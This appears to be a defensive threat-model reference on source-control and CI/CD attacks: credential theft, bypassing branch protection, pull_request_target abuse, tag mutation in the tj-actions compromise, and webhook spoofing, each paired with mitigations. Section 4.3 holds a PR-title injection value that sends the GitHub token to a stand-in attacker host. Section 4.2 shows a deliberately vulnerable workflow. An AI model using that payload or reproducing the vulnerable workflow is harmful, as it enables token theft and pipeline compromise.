# Source-Control Threats

> Sources: GitHub Docs *Security hardening for GitHub Actions* and *Branch protection rules / Repository rulesets* (`docs.github.com`, retrieved 2026-05-20); GitLab Docs *CI security best practices* (`docs.gitlab.com/ee/ci/security/`, retrieved 2026-05-20); Bitbucket and Azure DevOps repository security documentation; CISA AA22-110A and GitHub Security Lab analyses of the April 2022 Heroku / Travis OAuth incident; OWASP Top 10 CI/CD Security Risks v1.0 (CICD-SEC-1, CICD-SEC-2, CICD-SEC-4); CISA / NSA *Defending CI/CD Environments* (June 2023) §"Authentication and access mitigations"; CrowdStrike *SUNSPOT Malware: A Technical Analysis* (January 2021); StepSecurity and Wiz analyses of the tj-actions/changed-files compromise (CVE-2025-30066, March 2025; Wiz analysis at `wiz.io/blog/github-action-tj-actions-changed-files-supply-chain-attack-cve-2025-30066`; CISA alert at `cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files`). <!-- Audited 2026-05-20: tj-actions citations verified against source-verification table; URL paths added explicitly --> <!-- Audited 2026-09-16: GitHub / GitLab docs are living pages (re-read 2026-09-16, no structural change to rulesets, push protection or pull_request_target guidance); tj-actions / Heroku-Travis / SUNSPOT citations historical and unchanged; immutable releases GA noted in §6.2 -->

The source-control management (SCM) platform is the front door to the pipeline. A compromised contributor account, a bypassed branch-protection rule, a forged signed commit, an unreviewed fork PR running under `pull_request_target` — each is enough to inject code that the rest of the pipeline trusts. This file enumerates the threat surface of the SCM layer specifically; for what the pipeline does with that source afterwards, see `build-environment-threats.md`.

## Table of contents

1. The repository as front door — threat surface
2. Account and credential compromise
3. Branch protection and repository rulesets — what they prevent and how they're bypassed
4. Pull-request abuse and poisoned pipeline execution
5. Signed commits and signed tags
6. Force-push, history rewriting, and tag mutability
7. Secret scanning, push protection, and history leakage
8. Dependabot, Renovate, and bot accounts as a threat surface
9. Fork-PR token leakage and the `pull_request_target` footgun
10. Webhook spoofing and replay
11. Repository transfer, default-branch poisoning, and platform admin abuse
12. Detection — what to watch for in the SCM audit log
13. Cross-references and live sources

---

## 1. The repository as front door — threat surface

Everything downstream — builds, signatures, deployments — is conditional on the integrity of the source. STRIDE on the SCM platform produces a recognisable set of threats:

| STRIDE | Threat on the SCM |
|---|---|
| Spoofing | Forged signed commit; bot impersonation; PR submitted under attacker-controlled fork; webhook delivered without HMAC validation. |
| Tampering | Force-push rewrite of history; merged commit replaced by a re-pushed tag; admin-bypass of branch protection; ruleset deactivation by privileged actor. |
| Repudiation | Audit log retention shorter than the median detection time; commit pushed under forged author; deletion of branch removes evidence. |
| Information disclosure | Secret committed and removed (still in history); private repo cloned via stolen OAuth token (Heroku / Travis 2022); GitHub Apps with read-org granting visibility across the tenant. |
| Denial of service | Pipeline-loop exhaustion via malicious PR floods; Dependabot-loop runaway updates; license-bot or formatter-bot triggered in infinite loops. |
| Elevation of privilege | Admin-bypass on protected branches; CODEOWNERS file with weak coverage; Dependabot's elevated tokens used by a malicious workflow; `pull_request_target` event giving fork code the target repo's permissions. |

Treat the SCM platform's own controls — branch protection, rulesets, signed commits, push protection, audit log — as security-critical configuration. They are not just *good practice*. They are *the security posture* of the source.

---

## 2. Account and credential compromise

The compromise of a developer or bot account is the most common initial-access vector. CISA / NSA *Defending CI/CD Environments* (June 2023) lists this as Threat Scenario 1: *"MCAs acquire a developer's credential to access a Git repository service (e.g., stolen personal token, SSH key, browser cookie, or login password). Typically, an MCA will go after 1) valid accounts for a source code repository, 2) valid accounts for a CI/CD Service, or 3) valid admin account of a server hosting a source code repository."*

### 2.1 Credential classes to enumerate on the model

- **Password + MFA.** The dominant pattern; phishing-resistant MFA (FIDO2 / WebAuthn / passkeys) materially reduces takeover risk. SMS / TOTP MFA remain susceptible to phishing and SIM-swap.
- **SSH keys.** Stored on developer laptops, sometimes without passphrases; exfiltrated by infostealers. GitHub and GitLab allow per-key authorisation, audit, and last-used reporting.
- **Personal Access Tokens (PATs).** Long-lived bearer credentials with broad scopes. The default-scope PATs that compromised tj-actions had `repo`, `workflow`, and `admin:repo_hook` — enough to retag every release. Move to *fine-grained PATs* (GitHub) or *project / group access tokens* (GitLab) wherever the operation allows.
- **OAuth tokens issued to third-party apps.** Heroku and Travis CI's stolen 2022 OAuth tokens accessed *dozens* of private repos at organisations integrating those services. *(GitHub Security blog, April 2022; Heroku post-incident communications, April–May 2022.)*
- **GitHub App / GitLab Application installation tokens.** Short-lived (≤1 hour for GitHub Apps) and scoped to specific permissions — substantially safer than PATs for automation, but only if the App itself is well-guarded.
- **Browser session cookies.** Infostealer malware on developer endpoints extracts session cookies that bypass MFA. AnyDesk, Okta, Microsoft, Cloudflare, and others have publicly attributed incidents to this vector since 2023. Mitigation: short session lifetimes, device-bound sessions, conditional-access policies tied to managed devices.

### 2.2 Mitigations

- Mandatory phishing-resistant MFA for all human accounts; FIDO2 hardware keys or platform authenticators (Touch ID / Windows Hello) for the highest-risk roles.
- SSO with conditional access (managed-device enforcement, location-based, risk-based) where the platform supports it.
- Default to **fine-grained PATs** with explicit repository scopes and a maximum lifetime; deny org-wide classic-PAT creation by policy. *(GitHub: enforce SSO and require PAT expiration; GitLab: enforce expiration on PATs and project access tokens.)*
- Replace long-lived PATs with **GitHub Apps** or **GitLab Apps** for automation. Tokens become installation-scoped and short-lived.
- Inventory existing OAuth installations and audit periodically — *who installed this app, what scopes does it have, when was it last used?*
- Monitor PAT and OAuth-token usage for anomalies: new IPs, new user agents, sudden privilege escalation, mass repository read access.

---

## 3. Branch protection and repository rulesets — what they prevent and how they're bypassed

### 3.1 What branch protection / rulesets are supposed to prevent

Per GitHub Docs *Branch protection rules / Repository rulesets* and GitLab Docs *Protected branches*:

- Direct pushes to protected branches.
- Force-pushes to protected branches.
- Branch deletion on protected branches.
- Merges without required reviewers (and optionally code-owner reviewers).
- Merges without required status checks passing.
- Merges of commits not signed.
- Merges without linear history.

Apply each to `main` (or whichever branch the deploy pipeline trusts), to release branches, and — critically — to any branch that infrastructure-as-code or GitOps reconciles against.

### 3.2 How they get bypassed

The CICD-SEC-1 *"Insufficient Flow Control Mechanisms"* and CICD-SEC-5 *"Insufficient PBAC"* threats land here. Recurring patterns:

- **"Administrators can bypass" is on.** Default behaviour on legacy GitHub branch-protection rules. An admin (or anyone with the admin role) can merge a PR that doesn't meet the required-reviewer / required-status-check policy. Mitigation: switch to **Repository Rulesets** (GitHub, 2023+) with *enforcement status: active* and *bypass: none* (or limited to a specific break-glass team).
- **Required reviewers count is one, and the one reviewer is the PR author.** Required-review counts as zero approvals when the only reviewer is the same identity that opened the PR. CISA / NSA *"Utilize two-person rules (2PR) for all code updates"* maps here.
- **Required status checks are stale-tolerant.** *"Require branches to be up to date before merging"* is off, so a PR can merge even though the status check ran against an outdated SHA that didn't include the malicious change.
- **CODEOWNERS file coverage gaps.** A path with no CODEOWNERS entry has no required reviewer. Mitigation: a top-level `*` rule plus more-specific overrides; review the file when paths are added.
- **Protection applies to `main` but not to the GitOps repo's release branches.** ArgoCD watches `prod` or `release/*`; those branches have no protection; PRs merge straight in.
- **Rulesets disabled by a privileged actor.** A compromised admin removes the ruleset, pushes the malicious change, restores the ruleset. Mitigation: alert on ruleset / branch-protection configuration changes in the audit log.
- **Bypass list contains automation accounts.** Convenient for bots; catastrophic when a bot is compromised (tj-actions 2025).
- **Linear-history requirement off.** Merge commits can include unreviewed parents brought in via the merge.

Mitigation pattern: **default-deny rulesets, no admin bypass, two-person rule enforced via required-reviewer count ≥1 *not including author*, code-owner-enforced review, required signed commits on the branch, linear history.**

---

## 4. Pull-request abuse and poisoned pipeline execution

OWASP CICD-SEC-4 *Poisoned Pipeline Execution (PPE)*. The most common patterns:

### 4.1 Untrusted code running on the build runner via PR event

A PR from a fork triggers a workflow (`on: pull_request`) that runs the PR's code on the runner. The workflow has *read-only* access to repo secrets by default on `pull_request` — but anything the workflow does (`npm test`, `pytest`, `make test`) is *attacker-controlled code execution* on the runner. The attacker can:

- Read the workflow's environment (including OIDC tokens if minted).
- Egress to any IP the runner can reach.
- Influence build outputs that flow into deployment.

Mitigation: untrusted test runs in a separate, secrets-free job with `permissions: {}`; required reviewer approval before secret-bearing jobs run on PRs from first-time contributors; consider `Require approval for all outside collaborators` for the highest-risk repos.

### 4.2 `pull_request_target` privilege escalation

`pull_request_target` is a GitHub Actions event that runs the workflow **in the context of the target repo** (not the PR's fork) with **write permissions and secrets**. It exists to let workflows label, comment, or assign reviewers on community PRs. It is a footgun if combined with `actions/checkout` of the PR's HEAD:

```yaml
# DANGEROUS — runs attacker-controlled code with target-repo write tokens
on: pull_request_target
jobs:
  ci:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm install && npm test
```

The attacker submits a PR whose `package.json` runs arbitrary code. The runner has the target's `GITHUB_TOKEN` with write permission. Multiple high-profile incidents (Microsoft repos, Apache, others) have followed this exact pattern. Mitigation: use plain `on: pull_request` for build/test; reserve `pull_request_target` for *non-checkout* jobs (labelling, commenting); if you must check out PR code under `pull_request_target`, run only on PRs from collaborators or after explicit approval.

### 4.3 PR-title and PR-body shell injection

A workflow step like `echo "${{ github.event.pull_request.title }}"` interpolates the PR title into the shell as code. An attacker submits a PR with a title `"$(curl evil/$GITHUB_TOKEN)"` and reads the token via the runner's egress.

Mitigation: never interpolate `github.event.*` user-controlled fields directly into `run:` strings. Use `env:` to capture them into environment variables, then reference the environment variable from the script — which the shell treats as data, not code:

```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "$PR_TITLE"
```

GitHub's *Security hardening for GitHub Actions* §"Understanding the risk of script injections" lists this pattern verbatim.

### 4.4 PR-merge as deploy trigger without separate review

GitOps controllers (`gitops-threats.md`) and auto-deploy pipelines often trigger on merge to `main` with no additional gate. A PR that merges with one approval reaches production; *the PR approval is the deploy approval*. This is fine only if the PR-approval gate is enforced and trustworthy. Treat *who can approve PRs* as *who can deploy*.

---

## 5. Signed commits and signed tags

### 5.1 Why they matter

A signed commit binds the commit content to a key (GPG, SSH, or Sigstore gitsign certificate) that the SCM platform recognises. A signed tag does the same for the tag pointer. Without signing, a commit's `author` and `committer` fields are arbitrary strings the SCM platform does not verify. With signing required on the branch, an attacker who compromises one developer's credential cannot push a commit attributed to another developer.

GitHub, GitLab, Bitbucket, and Azure DevOps all support GPG and SSH commit signing; GitHub additionally supports Sigstore-backed `gitsign` (`docs.sigstore.dev/cosign/signing/gitsign/`).

### 5.2 Common gaps

- **Signing is supported but not required.** A protected branch allows unsigned commits; only some commits are signed; verification is decorative. Mitigation: `Require signed commits` on protected branches.
- **The platform's own verification is the only check.** Some teams want external verification (e.g. via the *Vigilant mode* GitHub setting, which marks commits as "Unverified" rather than blocking them).
- **Compromise of the signing key.** A leaked GPG private key forges signed commits indefinitely until revoked. Short-lived Sigstore-issued certificates (`gitsign`) bound to OIDC identity bypass this — the certificate is valid for ~10 minutes, the identity binding lives in the rekor transparency log.
- **Bot-signed commits via shared key.** Renovate or Dependabot signs with a service key that many people effectively control. Mitigation: dedicated bot identity in a hardware module; or accept unsigned bot commits but constrain bot scope tightly.
- **Signed commits on `main` only, not on release branches.** The release-branch path becomes the gap.

### 5.3 Practical pattern

For high-assurance projects: required signed commits on every branch the build trusts; Sigstore-backed `gitsign` for individual developers; GitHub App / GitLab App for bots with short-lived installation tokens. Pair with the `Signed-Releases` check in OpenSSF Scorecard (see `supply-chain-frameworks.md` §8). <!-- Audited 2026-09-16: corrected to the canonical Scorecard v5.5.0 check name (there is no `commit-signing` check) and section pointer §4 → §8 -->

---

## 6. Force-push, history rewriting, and tag mutability

### 6.1 Force-push attacks

A force-push rewrites history. Even with branch protection, force-push to *unprotected* branches is allowed by default. Common abuse:

- An attacker with write access force-pushes to delete forensic evidence of their commits (e.g. after exfiltrating a secret committed in error).
- A developer rebases-and-force-pushes a feature branch that another contributor has already pulled, breaking history reconciliation.
- A force-push redirects the SHA that a CI pipeline runs against between trigger and execution (TOCTOU on the pipeline).

Mitigation: disable force-push on protected branches; on long-lived feature branches, enforce push protection or require linear history; alert on force-push events in the audit log.

### 6.2 Tag mutability

A Git tag is a pointer; it can be moved by anyone with push access unless it is signed and the platform refuses to move signed tags. **The tj-actions/changed-files 2025 compromise worked entirely through tag mutability** — the attacker, holding a maintainer PAT, moved every `v1`, `v2`, … `v45` tag to point at a malicious commit. Consumers who referenced `tj-actions/changed-files@v45` (a tag) got the malicious commit on their next workflow run. Consumers who pinned by full commit SHA (`tj-actions/changed-files@<sha>`) were unaffected.

Mitigations:

- **Pin third-party Actions to a 40-character commit SHA, not a tag.** Use Dependabot or Renovate to update the pin with a PR (which is then code-reviewed).
- **Require signed, non-moveable tags for releases.** GitHub **immutable releases** (generally available 28 October 2025) lock a release's tag against moves and deletion, freeze its assets after publication, and attach a Sigstore-format attestation — enable them at the organisation level on any repository that publishes an Action. The separate *Immutable Actions* content-addressed packaging preview should be checked against current GitHub release notes. <!-- Audited 2026-09-16: immutable releases GA per github.blog/changelog/2025-10-28-immutable-releases-are-now-generally-available/, retrieved 2026-09-16; replaces the "in preview as of 2025" Immutable Actions note -->
- **Audit-log alerts on tag moves** in critical repositories.

### 6.3 Default-branch poisoning

Renaming `main` ↔ `master` mid-incident leaves branch protection rules pointing to a non-existent name; the renamed branch becomes effectively unprotected. Default-branch protection should be enforced *by default* on new repos and audited periodically.

---

## 7. Secret scanning, push protection, and history leakage

### 7.1 The problem

A secret committed and later removed remains in the Git history forever. Anyone with access to the repository — including past contributors, mirrors, forks — can retrieve it. *Removal is not revocation.* Per CISA / NSA *Defending CI/CD Environments* §"Exposure of secrets" and OWASP CICD-SEC-6: any leaked secret must be rotated, not just removed.

### 7.2 Detection

- **Push-time secret scanning.** GitHub Push Protection (free for public repos; paid for private); GitLab Secret Push Protection; TruffleHog `pre-commit` hooks; Gitleaks `pre-commit` hooks. These block the *push* containing the secret. The earlier the better — pre-commit local hook beats server-side push protection beats post-commit scan.
- **History scanning.** TruffleHog, Gitleaks, GitGuardian, GitHub Secret Scanning, GitLab Secret Detection. Scans existing history for known-pattern secrets (AWS keys, GitHub PATs, Stripe keys, JWTs, SSH private keys, etc.). Many platforms also notify the secret's *issuer* (GitHub partners with AWS, Stripe, etc.) so the secret can be revoked automatically.
- **Evasion of secret scanning.** Attackers committing secrets with prefix obfuscation (`AKIA` → `A K I A` or base64-encoded blocks); pre-encrypted secrets; secrets in binary blobs the scanner skips. Mitigation: defence-in-depth with both pattern and entropy-based scanning.

### 7.3 Hygiene around accidental commits

If a secret is committed:

1. Rotate the secret first.
2. Then rewrite history with `git filter-repo` (or BFG Repo-Cleaner) — purely to reduce surface for opportunistic discovery.
3. Force-push the rewritten history (this is one of the rare legitimate force-pushes).
4. Notify any consumers that pulled the affected commits.

Per CISA / NSA *"Secure secrets"*: *"Never pass secrets in plaintext anywhere in the pipeline."* The earliest gate is the local `pre-commit` hook.

---

## 8. Dependabot, Renovate, and bot accounts as a threat surface

Dependency-update bots like Dependabot (GitHub), Renovate (Mend), Greenkeeper (deprecated), Snyk PRs, and security-only bots are essential for dependency hygiene — *and they are highly privileged identities running in the repo*. Threats to consider:

- **Dependabot's elevated permissions.** Dependabot's `GITHUB_TOKEN` has read/write access to the repo and, until configured otherwise, access to secrets in *all* environments (not just the Dependabot environment). A malicious workflow can be added to a Dependabot PR that runs with full token power. *Mitigation:* GitHub's *Dependabot secrets* (separate from Actions secrets); review every workflow change that runs on `dependabot/*`.
- **Auto-merge on Dependabot PRs.** Auto-merge turns dependency-bot output into deploy-time changes. A compromised upstream package (or a typosquat that resembles the real one) flows straight to production. Mitigation: human approval before auto-merge; restrict auto-merge to patch-version bumps on dependencies with known integrity histories.
- **Bot impersonation.** Dependabot pushes commits under `dependabot[bot]`. An attacker who can push under that name (via a compromised PAT, via a webhook, via a misconfigured GitHub App) can impersonate the bot. Mitigation: require signed commits for the bot (Dependabot supports GPG signing in 2024+).
- **Bot's third-party integrations.** Renovate as a SaaS reads your repo with its own credentials. A compromise of Mend's infrastructure exposes those credentials. Self-hosted Renovate moves the trust boundary into your infrastructure.

Inventory all bot accounts; for each, document the privileges, the lifetime of the token, and the alert path if it is compromised.

---

## 9. Fork-PR token leakage and the `pull_request_target` footgun

Covered in §4.2 — repeated here as a standalone threat because it is the most common single CI/CD-related GitHub Actions vulnerability class. Public disclosures of `pull_request_target` abuse since 2021 have hit Microsoft, GitHub itself (in its own repos), Snyk, and many others. *(Cycode / Synacktiv / Adnan Khan's research on `pull_request_target` and on workflow injection more broadly is the canonical literature.)*

A second class of fork-PR risk is **artefact leakage from PR builds**. A PR build that uploads its build artefact to a registry the deploy job later pulls from creates a path for the PR's code to be deployed. Mitigation: never deploy artefacts produced by PR builds; build a fresh artefact in a privileged job triggered by merge.

A third is **GITHUB_TOKEN-scope drift across reusable workflows**. A reusable workflow inherits its caller's token. If a workflow is called from a public-facing context and from a deploy context, the same workflow file's permissions are exposed differently in each. Mitigation: tighten `permissions:` at the workflow and job level to the minimum each context needs.

---

## 10. Webhook spoofing and replay

GitHub, GitLab, Bitbucket, and Azure DevOps all deliver webhooks for push, PR, and other events. Each platform signs the webhook payload with an HMAC. A receiver that does not verify the HMAC accepts forged push events from any origin. Common consequences:

- **CI triggered on attacker-controlled payload.** The receiver thinks a push occurred; it runs `git clone` against the attacker's repo URL embedded in the payload; the build runs attacker code.
- **Slack / Teams / PagerDuty integrations spoofed.** Notifications appear to come from the SCM but inject phishing links.
- **Replay attacks.** A receiver that doesn't track delivery IDs accepts the same webhook twice — sometimes useful for forcing duplicate deploys.

Mitigations:

- Always verify the webhook signature against the configured secret. Reject the request on mismatch.
- Track delivery IDs to detect replay.
- Restrict the receiver's network ingress to the platform's known IP ranges where possible.
- Use platform-managed webhooks (e.g. GitHub Apps) over generic HTTP webhooks where possible.

---

## 11. Repository transfer, default-branch poisoning, and platform admin abuse

- **Repository transfer.** An adversary who tricks an owner into transferring a repo to their account immediately publishes a release; downstream consumers pulling by tag receive the malicious release. Mitigation: alert on `repo.transferred` audit events.
- **Repo archival and resurrection.** An archived repo's name is reusable. An attacker creates a new repo with a previously trusted name; consumers who pin by name (not by owner + SHA) follow. Mitigation: pin by full `owner/repo@sha`.
- **Default-branch poisoning.** Covered in §6.3.
- **Org owner / admin abuse.** Org-level owners on GitHub or top-level groups on GitLab can read every private repo, modify every ruleset, install any GitHub App. Mitigation: minimum number of org owners; mandatory hardware-key MFA for the owner role; just-in-time elevation (`octosts`, custom JIT systems) for owner-level operations; alerting on owner-team membership changes.
- **GitHub App installation by a privileged user.** A user with org-install rights can install a malicious App that requests broad scopes. Mitigation: restrict App installation to a small approver group; require security review of any new App with `repo` or `admin:*` scope.

---

## 12. Detection — what to watch for in the SCM audit log

Per CISA / NSA *Defending CI/CD Environments* §"Keep audit logs": *"An audit log should provide clear information on who committed, reviewed, and deployed what, when, and where."* Specific high-signal events:

- Branch-protection or ruleset disabled, modified, or deleted.
- Admin or owner team membership change.
- New GitHub App / GitLab App installed with broad scopes.
- New PAT or fine-grained PAT created with `repo` or `workflow` scope.
- OAuth token used from a new IP / new country / new user-agent.
- Tag move on a release-tagged ref (especially in a repository hosting a published GitHub Action).
- Force-push to a protected or release branch.
- Repository transfer.
- Webhook secret rotation or webhook URL change.
- Mass clone of private repositories by a single token (Heroku / Travis 2022 pattern).
- Workflow file change in a PR from an outside contributor.

For each, define the alert severity, the on-call rotation, and the response runbook. Many teams enrich audit-log events into a SIEM (Splunk, Sentinel, Google Security Operations (formerly Chronicle), Panther) <!-- Audited 2026-09-16: Chronicle renamed Google Security Operations --> where SCM events sit alongside cloud-control-plane events. Cross-reference `cloud-iam-and-identity.md` and `cloud-incident-case-studies.md`.

---

## 13. Cross-references and live sources

- For what the runner does with the source once it gets there (PPE, OIDC, secrets in env, third-party Actions, cache poisoning, self-hosted runners), see `build-environment-threats.md`.
- For dependency-level threats triggered from the source (lockfile pins, package-manager hooks running in the runner), see `dependency-and-registry-threats.md`.
- For ArgoCD / Flux watching the source and reconciling to a cluster, see `gitops-threats.md`.
- For the SolarWinds 2020 build-host compromise, the CodeCov 2021 leaked-key incident, the Heroku / Travis 2022 OAuth-token theft, and the tj-actions/changed-files 2025 maintainer-PAT compromise, see `cicd-case-studies.md` §§1, 2, 3, 6.
- For the framework underneath signed commits and the relationship to Sigstore, see `supply-chain-frameworks.md` §3.
- For requirements covering 2PR, MFA, audit logging, SSO with conditional access, see `requirements-cookbook.md` §§3.1, 8.6.
- For ATT&CK techniques (T1078 Valid Accounts, T1098 Account Manipulation, T1195 Supply Chain Compromise, T1199 Trusted Relationship, T1528 Steal Application Access Token), see `mitre-attack-cloud-and-containers.md`.

Live sources to fetch when applying this file:

- GitHub Docs *Security hardening for GitHub Actions* (`docs.github.com/en/actions/security-guides/security-hardening-for-github-actions`).
- GitHub Docs *Repository rulesets* (`docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets`).
- GitHub Docs *Push protection for repositories and organizations* (`docs.github.com/en/code-security/secret-scanning/push-protection-for-repositories-and-organizations`).
- GitLab Docs *Protected branches* (`docs.gitlab.com/ee/user/project/protected_branches.html`).
- OWASP CI/CD Top 10 entries CICD-SEC-1, CICD-SEC-2, CICD-SEC-4, CICD-SEC-5, CICD-SEC-6 (`owasp.org/www-project-top-10-ci-cd-security-risks/`).
- CISA / NSA *Defending CI/CD Environments* (June 2023, `media.defense.gov`).
- GitHub Security Lab and Adnan Khan's `pull_request_target` write-ups (`securitylab.github.com`).

[Gap — GitHub *immutable releases* are GA (28 October 2025); the *Immutable Actions* packaging model and signed-tag enforcement are still evolving as of the September 2026 retrieval; check current GitHub release notes for the production-ready feature set. Vendor-confidential incident data on internal Git platforms is deliberately out of scope.]
